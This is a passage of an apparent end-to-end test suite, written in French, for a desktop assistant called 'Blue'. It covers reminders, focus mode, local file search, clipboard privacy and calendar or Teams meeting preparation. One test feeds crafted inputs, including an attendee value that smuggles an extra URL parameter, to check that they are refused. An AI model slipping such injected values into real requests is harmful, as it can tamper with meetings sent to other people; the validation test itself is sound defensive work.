    chk(reveil && reveil.endormis === 2 && reveil.notes.length === 1 && reveil.notes[0] === 'Pendant votre absence : fermer les volets ; sortir le chien' && ditReveil.length === 1 && /^Pendant votre absence :\n• fermer les volets, (hier )?à \d\d:\d\d\n• sortir le chien, (hier )?à \d\d:\d\d/.test(ditReveil[0]) && !lireRappels().length,
      'au réveil de l\'ordinateur, ce qui est dû pendant la veille sonne aussitôt : deux rappels manqués, une seule notification et un seul signal', { reveil, ditReveil, reste: lireRappels() });
    /* sans réveil signalé par le système : l'heure revue toutes les 30 s (3 s en essai) fait sonner ce qu'un minuteur
       endormi a manqué */
    const nLinge = (await notes()).length, idsLinge = await programmerRappels([['rentrer le linge', 20 * 6e4]]);
    const endormiLinge = await app.evaluate((e, ids) => global.blueEtat.dormir ? global.blueEtat.dormir(ids, 36e5) : 0, idsLinge);
    await ditEnEntier(/^Rappel : rentrer le linge/);
    const ditLinge = (await reps()).filter(t => /rentrer le linge/.test(t)), notesLinge = (await notes()).slice(nLinge).map(x => x.corps);
    chk(endormiLinge === 1 && ditLinge.length === 1 && /^Rappel : rentrer le linge \(c'était pendant mon absence\)\./.test(ditLinge[0]) && notesLinge.join('|') === '(en retard) rentrer le linge' && !lireRappels().length,
      'sans réveil signalé, la vérification de l\'heure fait sonner ce qu\'un minuteur endormi a manqué (en retard, dit comme tel)', { endormiLinge, ditLinge, notesLinge, reste: lireRappels() });
    /* le disque plein à l'heure d'un rappel : rappels.json ne s'écrit pas, mais la notification part et Blue le dit (le
       rappel, resté sur le disque, sonnerait encore au prochain démarrage) ; la panne, posée, sonnée et retirée dans le
       même appel au processus principal, ne touche rien d'autre */
    const nPlein = (await notes()).length, idsPlein = await programmerRappels([['appeler la banque', 20 * 6e4]]);
    const plein = await app.evaluate((e, ids) => {
      const fs = process.mainModule.require('fs'), vrai = fs.writeFileSync, x = global.blueEtat; let rates = 0;
      if (!x.dormir || !x.verifier) return null;
      fs.writeFileSync = function (f, ...a) { if (/rappels\.json$/.test(String(f))) { rates++; throw Object.assign(new Error('ENOSPC: no space left on device, open \'' + f + '\''), { code: 'ENOSPC', syscall: 'open', path: String(f) }); } return vrai.call(this, f, ...a); };
      try { const n = x.dormir(ids, 36e5); x.verifier(); return { endormis: n, rates: rates }; } finally { fs.writeFileSync = vrai; }
    }, idsPlein).catch(e => ({ erreur: String(e && e.message || e).slice(0, 200) }));
    await ditEnEntier(/^Rappel : appeler la banque/);
    const notesPlein = (await notes()).slice(nPlein).map(x => x.corps), ditPlein = (await reps()).filter(t => /appeler la banque/.test(t));
    const resteMemoire = (await page.evaluate(() => window.bureau.rappels.lister())).filter(x => x.texte === 'appeler la banque').length;
    chk(plein && plein.endormis === 1 && plein.rates >= 1 && notesPlein.join('|') === '(en retard) appeler la banque' && ditPlein.length === 1 && /^Rappel : appeler la banque/.test(ditPlein[0]) && !resteMemoire,
      'le disque plein à l\'heure d\'un rappel : la notification part quand même, et Blue le dit', { plein, notesPlein, ditPlein, resteMemoire });
    /* le fichier, de nouveau à l'image de la mémoire, pour la suite */
    await page.evaluate(id => window.bureau.rappels.annuler(id), idsPlein[0]).catch(() => {});

    console.log('═══ LA CONCENTRATION (D8)');
    const discretDe = () => page.evaluate(() => { const d = document.querySelector('#blueIle .blue-direct'); return { discret: typeof window.blue.discret === 'function' ? window.blue.discret() : null, mode: window.blue.ile.mode, direct: d && !d.hidden ? d.textContent : '' }; });
    r = await dire('Concentre-moi 25 minutes'); await attendre(3500);
    const conc = lireRappels().filter(x => x.type === 'concentration'), pendantConc = await discretDe();
    chk(/discret pendant 25 minutes/.test(r) && conc.length === 1 && conc[0].duree === 25 && Math.abs(conc[0].quand - (Date.now() + 25 * 6e4)) < 3e4 && pendantConc.discret === true && pendantConc.mode === 'compact' && /^Concentration · 2[45]:\d\d$/.test(pendantConc.direct), '« concentre-moi 25 minutes » : il se fait discret, la bande garde le temps qui reste (depuis le 29/11/2026), et la fin est programmée dans 25 minutes', { r, conc, pendantConc });
    /* la personne peut l'ouvrir : « mes rappels » ne mêle pas la concentration aux rappels ; « combien de temps reste-t-il ? » */
    await page.evaluate(() => window.blue.ouvrir()); await attendre(600);
    const listeConc = await dire('Mes rappels'), reste = await dire('Combien de temps reste-t-il ?');
    chk(!/concentration/i.test(listeConc) && /Encore 2[45] minutes de concentration/.test(reste), 'pendant ce temps : « mes rappels » ne la mêle pas aux rappels, et il dit le temps qui reste', { listeConc, reste });
    /* un signal pendant la concentration attend ; à la fin, il félicite, puis le dit */
    await page.evaluate(() => { window.blue.fermer(); window.blue.signaler('Un message gardé pendant la concentration.'); }); await attendre(2500);
    const garde = await page.evaluate(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /gardé pendant la concentration/.test(x.textContent)));
    /* deux rappels sonnent pendant la concentration : leurs notifications partent à l'heure, Blue les garde ; un clic
       sur l'une l'ouvre et la dit tout de suite, toujours discret */
    const nConc = (await notes()).length, idsConc = await programmerRappels([['arroser le basilic', 6e4], ['relire la lettre', 6e4]]);
    for (const id of idsConc) await app.evaluate((e, id) => global.blueEtat.declencher(id), id);
    await attendre(1500);
    const notesConc = (await notes()).slice(nConc), gardesConc = (await reps()).filter(t => /arroser le basilic|relire la lettre/.test(t)).length;
    const clicConc = await app.evaluate((e, id) => !!(global.blueEtat.cliquer && global.blueEtat.cliquer(id)), (notesConc.find(x => x.corps === 'arroser le basilic') || {}).id || '');
    await ditEnEntier(/^Rappel : arroser le basilic/);
    const surClic = await page.evaluate(() => { const l = [...document.querySelectorAll('#blueIle .blue-rep')], r = l.filter(x => /^Rappel : arroser le basilic/.test(x.textContent)).pop(); return { mode: window.blue.ile.mode, discret: window.blue.discret(), dit: r ? r.textContent : '', gestes: r ? r.querySelectorAll('[data-demander]').length : 0, lettre: l.some(x => /relire la lettre/.test(x.textContent)), garde: l.some(x => /gardé pendant la concentration/.test(x.textContent)) }; });
    chk(notesConc.length === 2 && notesConc.map(x => x.corps).sort().join('|') === 'arroser le basilic|relire la lettre' && !gardesConc && clicConc && surClic.mode === 'expanded' && surClic.discret === true && /^Rappel : arroser le basilic\./.test(surClic.dit) && surClic.gestes === 3 && !surClic.lettre && !surClic.garde,
      'pendant la concentration, les notifications des rappels partent à l\'heure et Blue les garde ; un clic sur l\'une l\'ouvre sur ce rappel, dit tout de suite avec ses reports, toujours discret', { notesConc, gardesConc, clicConc, surClic });
    await page.evaluate(() => window.blue.fermer()); await attendre(600);
    const finie = await app.evaluate((e, id) => !!(global.blueEtat.declencher && global.blueEtat.declencher(id)), conc[0] ? conc[0].id : '');
    await page.waitForFunction(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /gardé pendant la concentration/.test(x.textContent)), null, { timeout: 10000 }).catch(() => {});
    const fin = await page.evaluate(() => { const l = [...document.querySelectorAll('#blueIle .blue-rep')], bravo = l.find(x => /^Bravo : 25 minutes de concentration/.test(x.textContent)); return { bravo: l.findIndex(x => x === bravo), garde: l.findIndex(x => /gardé pendant la concentration/.test(x.textContent)), encore: bravo ? [...bravo.querySelectorAll('[data-demander]')].map(b => b.dataset.demander).pop() || '' : '' }; });
    const apresConc = await discretDe();
    chk(!garde && finie && fin.bravo >= 0 && fin.garde > fin.bravo && /Concentre-moi 25 minutes/.test(fin.encore) && apresConc.discret === false && apresConc.mode === 'expanded' && !lireRappels().some(x => x.type === 'concentration'), 'à la fin, il sort et félicite (« Encore 25 minutes » à portée de clic), puis dit ce qui attendait', { garde, finie, fin, apresConc });
    await ditEnEntier(/^Rappel : relire la lettre/);
    const finRappels = await page.evaluate(() => { const l = [...document.querySelectorAll('#blueIle .blue-rep')].map(x => x.textContent); return { bravo: l.findIndex(t => /^Bravo : 25 minutes/.test(t)), lettre: l.findIndex(t => /^Rappel : relire la lettre/.test(t)), basilic: l.filter(t => /^Rappel : arroser le basilic/.test(t)).length, basilicAvant: l.findIndex(t => /^Rappel : arroser le basilic/.test(t)) }; });
    chk(finRappels.bravo >= 0 && finRappels.lettre > finRappels.bravo && finRappels.basilic === 1 && finRappels.basilicAvant >= 0 && finRappels.basilicAvant < finRappels.bravo, 'à la fin, le rappel gardé vient après les félicitations ; celui dit au clic, pendant la concentration, ne revient pas', finRappels);
    r = await dire('Concentre-moi 10 minutes'); await attendre(3000);
    await page.evaluate(() => window.blue.ouvrir()); await attendre(600);
    r = await dire('Arrête la concentration');
    const arretConc = await discretDe();
    chk(/j'arrête la concentration/.test(r) && !lireRappels().some(x => x.type === 'concentration') && arretConc.discret === false, '« arrête la concentration » : la fin n\'est plus programmée, et il n\'est plus discret', { r, arretConc });

    console.log('═══ CHERCHER DANS LE CONTENU DES FICHIERS (D8)');
    fs.writeFileSync(f('notes-portail.txt'), 'courses du samedi\nle code du portail est 4521\n');
    fs.mkdirSync(f('Travail'), { recursive: true }); fs.writeFileSync(f('Travail/projet.md'), '# Projet\nAppeler Paul à propos du chantier élevé\n');
    fs.writeFileSync(f('image.bin'), Buffer.concat([Buffer.from('le code du portail '), Buffer.from([0, 1, 2])]));
    const avantFouille = recus.length;
    r = await dire('Dans quel fichier j\'ai noté le code du portail ?');
    chk(/notes-portail\.txt/.test(r) && /ligne 2/.test(r) && /code du portail est 4521/.test(r) && !/image\.bin/.test(r), '« dans quel fichier j\'ai noté le code du portail ? » : le fichier, la ligne et l\'extrait, lus sur le poste (un fichier binaire est écarté)', r);
    r = await dire('Cherche « CHANTIER ELEVE » dans mes fichiers');
    const gestesFouille = await page.evaluate(() => [...document.querySelectorAll('#blueIle .blue-rep:last-child .blue-go')].map(b => b.textContent));
    chk(/projet\.md/.test(r) && /Travail/.test(r) && /ligne 2/.test(r) && gestesFouille.some(g => /Ouvrir projet\.md/.test(g)), 'sans casse ni accent, jusque dans un sous-dossier ; « Ouvrir » à portée de clic', { r, gestesFouille });
    /* plusieurs fichiers : « Ouvrir » au bout de chacun (avant, les trois premiers, sous la liste), et il ouvre le sien */
    fs.writeFileSync(f('zeb-a.txt'), 'premier zébulon\n'); fs.writeFileSync(f('Travail/zeb-b.txt'), 'un autre\nsecond ZEBULON\n');
    r = await dire('Cherche « zébulon » dans mes fichiers');
    const lf = (await lignesRep()).filter(l => /^• zeb-[ab]\.txt/.test(l.t)), ouvZeb = await cliquerSur(/^• zeb-b\.txt/, 'Ouvrir'); await attendre(700);
    const ouvertZeb = await app.evaluate(() => global.blueEtat.ouverts.slice(-1)[0]);
    fs.unlinkSync(f('zeb-a.txt')); fs.unlinkSync(f('Travail/zeb-b.txt'));
    chk(lf.length === 2 && lf.every(l => l.g.length === 1 && l.g[0][0] === 'Ouvrir' && l.g[0][1] === 'lien') && ouvZeb && /zeb-b\.txt$/.test(String(ouvertZeb)),
      'plusieurs fichiers trouvés : « Ouvrir » au bout de chacun, et le clic ouvre le sien', { r, lf, ouvertZeb });
    r = await dire('Cherche « hors du dossier permis » dans mes fichiers');
    chk(/Je ne trouve/.test(r) && recus.length === avantFouille, 'hors des dossiers permis, rien ; et ni la recherche ni ce qu\'il trouve ne part vers l\'IA', { r, envois: recus.length - avantFouille });
    /* une heure n'est pas un nom de fichier (qui, lui, se cherche par son nom) : elle se cherche dans le contenu, sur le poste */
    const avantHeure = recus.length; r = await dire('Dans quel fichier j\'ai noté 12.30 ?');
    chk(/^Je ne trouve « 12\.30 » dans aucun fichier/.test(r) && recus.length === avantHeure, '« dans quel fichier j\'ai noté 12.30 ? » : une heure n\'est pas un nom de fichier, elle se cherche dans le contenu, sur le poste', { r, envois: recus.length - avantHeure });

    console.log('═══ LE PRESSE-PAPIERS (D8)');
    await app.evaluate(({ clipboard }) => clipboard.writeText('Rendez-vous chez le dentiste mardi\nApporter la carte vitale'));
    const avantPresse = recus.length;
    r = await dire('Qu\'est-ce que j\'ai copié ?');
    chk(/Vous avez copié 2 lignes/.test(r) && /Rendez-vous chez le dentiste/.test(r) && recus.length === avantPresse, '« qu\'est-ce que j\'ai copié ? » : ce qu\'il contient, compté sur le poste, sans rien envoyer', { r, envois: recus.length - avantPresse });
    /* une panne (le presse-papiers ne se lit pas) : l'outil l'a dite, il garde la demande ; avant, il ne la « prenait »
       pas (sa phrase d'échec ne rendait rien) et les outils suivants, puis l'aide, la recevaient aussi */
    {
      await page.evaluate(() => { window.__routesP = []; window.__ecouteP = e => window.__routesP.push(e.detail); document.addEventListener('blue:route', window.__ecouteP); });
      const pose = await app.evaluate(({ clipboard }) => { try { clipboard.__lire = clipboard.readText; clipboard.readText = () => { throw new Error('presse-papiers illisible'); }; return true; } catch (e) { return false; } });
      const nPanne = await page.evaluate(() => document.querySelectorAll('#blueIle .blue-rep').length);
      await dire('Qu\'est-ce que j\'ai copié ?'); await attendre(1500);
      await app.evaluate(({ clipboard }) => { if (clipboard.__lire) { clipboard.readText = clipboard.__lire; delete clipboard.__lire; } });
      const panneP = await page.evaluate(n => { document.removeEventListener('blue:route', window.__ecouteP); return { reponses: [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).map(x => x.textContent.slice(0, 90)), routes: window.__routesP.map(x => x.route + ':' + (x.outil || '')) }; }, nPanne);
      chk(pose && panneP.reponses.length === 1 && /^Ce n'a pas été fait : /.test(panneP.reponses[0]) && panneP.routes.join() === 'outil:presse-papiers' && recus.length === avantPresse,
        'une panne dite par un outil (le presse-papiers illisible) : une seule réponse, la sienne, et la demande reste à lui (aucun autre outil ni l\'aide ne la reçoit) ; rien ne part', Object.assign({ pose }, panneP));
    }
    r = await dire('Explique ce que j\'ai copié');
    const carteP = /Je l'envoie à l'IA pour l'expliquer/.test(r), avantEnvoi = recus.length;
    r = await confirmer();
    const envoye = recus.slice(avantEnvoi).join('\n');
    chk(carteP && avantEnvoi === avantPresse && recus.length === avantEnvoi + 1 && /dentiste mardi/.test(envoye) && /rendez-vous chez le dentiste/i.test(r), '« explique ce que j\'ai copié » : une carte montre le texte ; il ne part qu\'à « Envoyer », une fois, et l\'IA l\'explique', { carteP, envois: recus.length - avantEnvoi, r });
    const rResume = await dire('Résume ce que j\'ai copié'), avantNon = recus.length;
    const nonP = await page.evaluate(() => { const b = [...document.querySelectorAll('#blueIle .blue-carte [data-non]')].pop(); if (b) b.click(); return !!b; }); await attendre(800);
    const apresNon = recus.length; r = await dire('Quelle est la capitale du Pérou ?');
    const suivante = recus.slice(apresNon).join('\n');
    chk(/pour le résumer/.test(rResume) && nonP && apresNon === avantNon && recus.length > apresNon && !/dentiste|vitale/.test(suivante), '« Annuler » : rien ne part ; et la question suivante part sans le texte copié ni son explication', { rResume, nonP, envois: apresNon - avantNon, fuite: /dentiste|vitale/.test(suivante) });
    /* le service en panne pendant l'explication (son quota) : la phrase simple de la discussion (I56), pas ce que le relais
       écrit ; « Réessayer », privé, refait la carte (rien ne part avant « Envoyer »), puis l'IA l'explique */
    /* la dernière réponse, lue une fois écrite jusqu'à ce qu'on y attend (jamais au milieu de sa frappe) */
    const lireFin = async re => { await repFinie(re); return page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || ''); };
    /* `ms` : une réponse très longue (« que sais-tu faire ? », plus de 2 000 caractères) s'écrit en plus de 10 s sur la machine
       Windows de la CI (14/11/2026 : lue au milieu de sa frappe, elle manquait des titres) */
    const repFinie = (re, ms) => page.waitForFunction(s => { const x = [...document.querySelectorAll('#blueIle .blue-rep')].pop(); return !!x && new RegExp(s).test(x.textContent) && !window.blue.ile.engine.parle && !document.getElementById('blueQ').disabled; }, re.source, { polling: 100, timeout: ms || 10000 }).then(() => true, () => false);
    panneTexte = 1;
    r = await dire('Explique ce que j\'ai copié'); const carteQ = /Je l'envoie à l'IA/.test(r), avantQ = recus.length;
    await confirmer(); await repFinie(/quota|pas été/);
    const quotaQ = await page.evaluate(() => { const x = [...document.querySelectorAll('#blueIle .blue-rep')].pop(); return x ? { texte: ((x.querySelector('.blue-txt') || {}).textContent || ''), reessayer: [...x.querySelectorAll('[data-reessayer]')].map(b => [b.dataset.reessayer, b.dataset.prive === '1']) } : {}; });
    const repriseQ = await page.evaluate(() => { const b = [...document.querySelectorAll('#blueIle .blue-rep [data-reessayer]')].pop(); if (b) b.click(); return !!b; });
    await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => {});
    const avantEnvoiQ = recus.length; r = await confirmer(); await repFinie(/dentiste/);
    r = ((await reps()).pop() || '');
    chk(carteQ && quotaQ.texte === 'Le service d\'IA a atteint son quota : réessayez dans une minute.' && quotaQ.reessayer.length === 1 && quotaQ.reessayer[0][0] === 'Explique ce que j\'ai copié' && quotaQ.reessayer[0][1]
      && repriseQ && avantEnvoiQ === avantQ + 1 && recus.length === avantQ + 2 && /rendez-vous chez le dentiste/i.test(r),
      'le service en panne pendant l\'explication : la phrase simple de la discussion, pas ce que le relais écrit ; « Réessayer » refait la carte, rien ne part avant « Envoyer », puis l\'IA l\'explique', { quotaQ, repriseQ, envois: recus.length - avantQ, r });
    panneTexte = 0;

    console.log('═══ L\'AGENDA DU POSTE');
    {
      /* un agenda posé dans Documents, demain : une réunion, un anniversaire (jour entier), un rendez-vous annulé */
      const jour = n => { const d = new Date(); d.setDate(d.getDate() + n); return d.getFullYear() + String(d.getMonth() + 1).padStart(2, '0') + String(d.getDate()).padStart(2, '0'); };
      const ics = (evts) => ['BEGIN:VCALENDAR', 'VERSION:2.0'].concat(...evts.map(e => ['BEGIN:VEVENT'].concat(e, ['END:VEVENT'])), ['END:VCALENDAR']).join('\r\n');
      fs.writeFileSync(f('agenda.ics'), ics([
        ['UID:a1', 'DTSTART:' + jour(1) + 'T093000', 'DTEND:' + jour(1) + 'T103000', 'SUMMARY:Réunion d\'équipe', 'LOCATION:Salle B'],
        ['UID:a2', 'DTSTART;VALUE=DATE:' + jour(1), 'DTEND;VALUE=DATE:' + jour(2), 'SUMMARY:Anniversaire de Paul'],
        ['UID:a3', 'DTSTART:' + jour(1) + 'T160000', 'SUMMARY:Rendez-vous annulé', 'STATUS:CANCELLED']]));
      const avantAgenda = recus.length;
      r = await dire('Qu\'est-ce que j\'ai demain ?');
      chk(/^Demain, \S+ \S+ \S+ :\n• toute la journée, Anniversaire de Paul\n• 09:30 à 10:30, Réunion d'équipe \(Salle B\)/.test(r) && !/annulé/.test(r), '« qu\'est-ce que j\'ai demain ? » : l\'agenda posé dans Documents, la journée entière d\'abord, puis les heures ; pas l\'annulé', r);
      const libre10 = await dire('Suis-je libre demain à 10h ?'), libre15 = await dire('Est-ce que je suis libre demain à 15h ?');
      chk(/^Non : demain à 10:00, vous avez Réunion d'équipe \(09:30 à 10:30\)/.test(libre10) && /^Oui, vous êtes libre demain à 15:00/.test(libre15), '« suis-je libre demain à 10h ? » : non, la réunion ; à 15h : oui', { libre10, libre15 });
      r = await dire('Quel est mon prochain rendez-vous ?');
      const rappeler = await page.evaluate(() => [...document.querySelectorAll('#blueIle .blue-rep:last-child [data-demander]')].map(b => b.dataset.demander));
      chk(/^Votre prochain rendez-vous : demain à 09:30, Réunion d'équipe \(Salle B\)/.test(r) && rappeler[0] === 'Rappelle-moi demain à 9h15 de Réunion d\'équipe', 'son prochain rendez-vous, et « Me le rappeler » un quart d\'heure avant, qui passe par la carte du rappel', { r, rappeler });
      const fenetre = await page.evaluate(async () => { try { await window.bureau.agenda.lire(0, 1e15); return 'accepté'; } catch (e) { return 'refusé'; } });
      chk(recus.length === avantAgenda && !recus.some(x => /Réunion d|Anniversaire de Paul|Salle B/.test(x)) && fenetre === 'refusé', 'rien de l\'agenda ne part vers l\'IA (ni les questions, ni les événements) ; une période de plus de 62 jours est refusée par le processus principal', { envois: recus.length - avantAgenda, fenetre });
      /* un rendez-vous à ajouter, une réunion à planifier (le propriétaire, 13/11/2026) : Blue les prépare, après sa carte,
         et la personne enregistre ou envoie dans son application ; il n'écrit pas l'agenda, et rien ne part vers l'IA */
      const reunions = () => app.evaluate(() => (global.blueEtat.reunions || []).slice()), dernierOuvert = () => app.evaluate(() => global.blueEtat.ouverts.slice(-1)[0]);
      const demainA = h => { const d = new Date(); d.setDate(d.getDate() + 1); d.setHours(h, 0, 0, 0); return d.getTime(); };
      const nR = (await reunions()).length;
      r = await dire('Ajoute un rendez-vous demain à 10h chez le coiffeur');
      const avantOui = (await reunions()).length, faitRv = await confirmer(), rv = (await reunions()).pop() || {}, agendaApres = fs.readFileSync(f('agenda.ics'), 'utf8');
      let icsEcrit = ''; try { icsEcrit = fs.readFileSync(rv.fichier, 'utf8'); } catch (e) { }
      const reluRv = A && icsEcrit ? A.entre(A.lire(icsEcrit), Date.now(), Date.now() + 3 * 864e5) : [];
      chk(/J'ouvre votre agenda sur ce rendez-vous/.test(r) && /Rendez-vous chez le coiffeur/.test(r) && /de 10:00 à 11:00/.test(r) && avantOui === nR && /Votre agenda s'ouvre/.test(faitRv) && rv.ou === 'agenda' && path.dirname(rv.fichier || '') === path.join(donnees, 'rendez-vous')
        && reluRv.length === 1 && reluRv[0].titre === 'Rendez-vous chez le coiffeur' && reluRv[0].debut === demainA(10) && reluRv[0].fin === demainA(11) && !/coiffeur/.test(agendaApres) && (await dernierOuvert()) === rv.fichier,
        '« ajoute un rendez-vous demain à 10h chez le coiffeur » : une carte, et rien avant « Ouvrir » ; puis un fichier .ics de ce seul rendez-vous, dans les données de Blue, que l\'application d\'agenda ouvre ; l\'agenda de la personne n\'est pas écrit', { r, faitRv, rv, reluRv });
      r = await dire('Planifie une réunion Teams demain à 15h avec paul@exemple.fr et awa@exemple.fr sur le budget');
      const avantTeams = (await reunions()).length, faitT = await confirmer(), rt = (await reunions()).pop() || {}; let uT = null; try { uT = new URL(rt.url); } catch (e) { }
      chk(/J'ouvre Teams sur cette réunion/.test(r) && /Le budget · avec paul@exemple\.fr et awa@exemple\.fr/.test(r) && /de 15:00 à 16:00/.test(r) && avantTeams === nR + 1 && /Teams s'ouvre/.test(faitT) && rt.ou === 'teams' && !!uT && uT.origin === 'https://teams.microsoft.com' && uT.pathname === '/l/meeting/new'
        && uT.searchParams.get('subject') === 'Le budget' && new Date(uT.searchParams.get('startTime')).getTime() === demainA(15) && new Date(uT.searchParams.get('endTime')).getTime() === demainA(16) && uT.searchParams.get('attendees') === 'paul@exemple.fr,awa@exemple.fr' && (await dernierOuvert()) === rt.url,
        '« planifie une réunion Teams demain à 15h avec … sur le budget » : une carte (le jour, l\'heure, le sujet, les invités), puis Teams ouvert sur sa fenêtre de nouvelle réunion déjà remplie', { r, faitT, rt });
      const sansHeure = await dire('Planifie une réunion Teams lundi');
      const forge = await page.evaluate(async () => {
        const t = Date.now() + 864e5, essai = async o => { try { await window.bureau.reunion.preparer(Object.assign({ quoi: 'teams', sujet: 'x', debut: t, fin: t + 36e5, journee: false, invites: [] }, o)); return 'accepté'; } catch (e) { return 'refusé'; } };
        return [await essai({ invites: ['https://exemple.fr/?a=b'] }), await essai({ invites: ['a@exemple.fr&subject=autre'] }), await essai({ quoi: 'autre' }), await essai({ sujet: '' }), await essai({ fin: t - 1 })];
      });
      const apresForge = (await reunions()).length;
      /* un poste sans Teams (« reunions » : « agenda ») : même demandée par la page, une réunion va à l'agenda, ses invités dans la description */
      reglage({ reunions: 'agenda' });
      const versAgenda = await page.evaluate(async () => { const t = Date.now() + 864e5; try { return await window.bureau.reunion.preparer({ quoi: 'teams', sujet: 'Point', debut: t, fin: t + 36e5, journee: false, invites: ['paul@exemple.fr'] }); } catch (e) { return { erreur: String(e) }; } });
      reglage();
      const ra = (await reunions()).pop() || {}; let icsA = ''; try { icsA = fs.readFileSync(ra.fichier, 'utf8'); } catch (e) { }
      chk(/À quelle heure/.test(sansHeure) && forge.every(x => x === 'refusé') && apresForge === nR + 2 && versAgenda.ou === 'agenda' && ra.ou === 'agenda' && /\r\nSUMMARY:Point\r\nDESCRIPTION:Avec paul@exemple\.fr\r\n/.test(icsA),
        'une réunion Teams sans heure : il la demande ; le processus principal refuse ce qui n\'a pas la forme d\'un rendez-vous (une adresse qui porte autre chose, une fin avant le début), et sans Teams dans les réglages il ouvre l\'agenda', { sansHeure, forge, apresForge, versAgenda, ra });
      /* une phrase qu'aucune règle ne prend va à l'IA, l'adresse masquée (COURRIEL_1) ; elle propose l'outil, et la carte montre la vraie adresse */
      const avantIA = recus.length;
      r = await dire('Trouve-nous un créneau commun avec awa@exemple.fr mardi à 11h pour parler recrutement');
      /* ce qui part de la personne : sa demande et ses échanges (les extraits de l'aide, eux, sont la documentation de Blue, avec ses exemples) */
      const messageR = (() => { try { return JSON.parse(recus[recus.length - 1]).messages.filter(x => x.role === 'user').pop().content; } catch (e) { return ''; } })();
      const partiR = (/<demande>([\s\S]*?)<\/demande>/.exec(messageR) || [])[1] || '', echangesR = (/<echanges>([\s\S]*?)<\/echanges>/.exec(messageR) || [])[1] || '', avantOuiIA = (await reunions()).length, faitIA = await confirmer(), ri = (await reunions()).pop() || {}; let uI = null; try { uI = new URL(ri.url); } catch (e) { }
      chk(recus.length === avantIA + 1 && /avec COURRIEL_1 mardi/.test(partiR) && !/awa|exemple|FICHIER_/.test(partiR) && !recus.slice(avantIA).some(x => /awa@/.test(x)) && /J'ouvre Teams sur cette réunion/.test(r) && /Recrutement · avec awa@exemple\.fr/.test(r) && avantOuiIA === apresForge + 1 && /Teams s'ouvre/.test(faitIA)
        && !/coiffeur|paul@|budget/i.test(echangesR) && !!uI && uI.searchParams.get('attendees') === 'awa@exemple.fr' && uI.searchParams.get('subject') === 'Recrutement' && new Date(uI.searchParams.get('startTime')).getHours() === 11 && new Date(uI.searchParams.get('startTime')).getDay() === 2,
        'l\'IA propose une réunion : l\'adresse de l\'invité est partie masquée, entière (COURRIEL_1, plus « awa@FICHIER_1 »), la carte montre la vraie, et Teams s\'ouvre après « Ouvrir » ; rien des rendez-vous préparés sur le poste n\'est parti (ni le sujet, ni les invités)', { parti: partiR, envois: recus.length - avantIA, r, faitIA, ri });
      /* un agenda donné dans les réglages remplace ceux de Documents ; un agenda introuvable est dit */
      fs.writeFileSync(path.join(tmp, 'perso.ics'), ics([['UID:p1', 'DTSTART:' + jour(1) + 'T180000', 'DTEND:' + jour(1) + 'T190000', 'SUMMARY:Cours de piano']]));
      reglage({ agenda: [path.join(tmp, 'perso.ics')] });
      const perso = await dire('Qu\'est-ce que j\'ai demain ?');
      reglage({ agenda: [path.join(tmp, 'absent.ics')] });
      const absent = await dire('Qu\'est-ce que j\'ai demain ?');
      reglage();
      chk(/18:00 à 19:00, Cours de piano/.test(perso) && !/Réunion/.test(perso) && /Je ne trouve aucun agenda/.test(absent), 'un agenda donné dans les réglages (« agenda ») remplace ceux de Documents ; introuvable, il le dit', { perso, absent });
    }

    console.log('═══ L\'AGENDA QUI PRÉVIENT');
    {
      /* des agendas à part, donnés dans les réglages le temps de ces essais seulement : aucun autre rendez-vous d'essai
         ne tombe près de l'heure de la suite (ceux de Documents sont demain) */
      const p2 = n => String(n).padStart(2, '0'), jourDe = ms => { const d = new Date(ms); return d.getFullYear() + p2(d.getMonth() + 1) + p2(d.getDate()); };
      const local = ms => { const d = new Date(ms); return jourDe(ms) + 'T' + p2(d.getHours()) + p2(d.getMinutes()) + '00'; };
      const ics = (nom, evts) => { const f = path.join(tmp, nom); fs.writeFileSync(f, ['BEGIN:VCALENDAR', 'VERSION:2.0'].concat(...evts.map(e => ['BEGIN:VEVENT'].concat(e, ['END:VEVENT'])), ['END:VCALENDAR']).join('\r\n')); return f; };
      const verifier = () => app.evaluate(() => !!(global.blueEtat.verifier && (global.blueEtat.verifier(), true)));
      const t0 = Date.now();
      /* dans 12 minutes, un rendez-vous ; aujourd'hui, une journée entière ; dans 50 minutes, un autre, trop loin encore */
      const demain = (d => new Date(d.getFullYear(), d.getMonth(), d.getDate() + 1).getTime())(new Date(t0));
      const alerte = ics('alerte.ics', [['UID:v1', 'DTSTART:' + local(t0 + 12 * 6e4), 'DTEND:' + local(t0 + 42 * 6e4), 'SUMMARY:Point avec Lou', 'LOCATION:Salle C'],
        ['UID:v2', 'DTSTART;VALUE=DATE:' + jourDe(t0), 'DTEND;VALUE=DATE:' + jourDe(demain), 'SUMMARY:Journée sans réunion'],
        ['UID:v3', 'DTSTART:' + local(t0 + 50 * 6e4), 'SUMMARY:Revue du soir']]);
      const avantAlerte = recus.length, nAlerte = (await notes()).length;
      reglage({ agenda: [alerte], prevenir: 15 });
      await verifier(); await ditEnEntier(/Point avec Lou/);
      /* (l'idée 6 telle que dessinée, rattrapée le 01/12/2026) après l'alerte, la bande garde le compte à rebours jusqu'au
         rendez-vous, sans son titre (il ne se lit qu'à l'aperçu) */
      {
        await attendre(500);
        const bandeVue = () => page.evaluate(() => { const c = document.querySelector('#blueIle .blue-compact'), d = document.querySelector('#blueIle .blue-direct'); return c && c.classList.contains('vivant') && d ? d.textContent.trim() : ''; });
        const bandeRdv = await bandeVue();
        await page.evaluate(() => window.blueBureau.sansRdv ? window.blueBureau.sansRdv() : null); await attendre(300);
        const bandeSans = await bandeVue();
        chk(/^Rendez-vous · 1[01]:\d\d$/.test(bandeRdv) && !/Rendez-vous/.test(bandeSans), 'après l\'alerte d\'un rendez-vous, la bande garde le compte à rebours jusqu\'à son heure (« Rendez-vous · 11:42 »), sans son titre', { bandeRdv, bandeSans });
      }
      /* au repos, « Prochain rendez-vous » (l'idée 20) : la petite île fermée dit l'heure et le titre du prochain rendez-vous
         d'aujourd'hui qui n'a pas commencé, lus sur le poste (ni la journée entière, ni celui d'après) ; rien ne part */
      {
        const quand = new Date(t0 + 12 * 6e4), attendu = quand.getDate() === new Date(t0).getDate() ? p2(quand.getHours()) + ':' + p2(quand.getMinutes()) + ' · Point avec Lou' : '';
        const avantRdv = recus.length;
        const rdv = await page.evaluate(() => window.blueBureau.rdv ? window.blueBureau.rdv() : null);
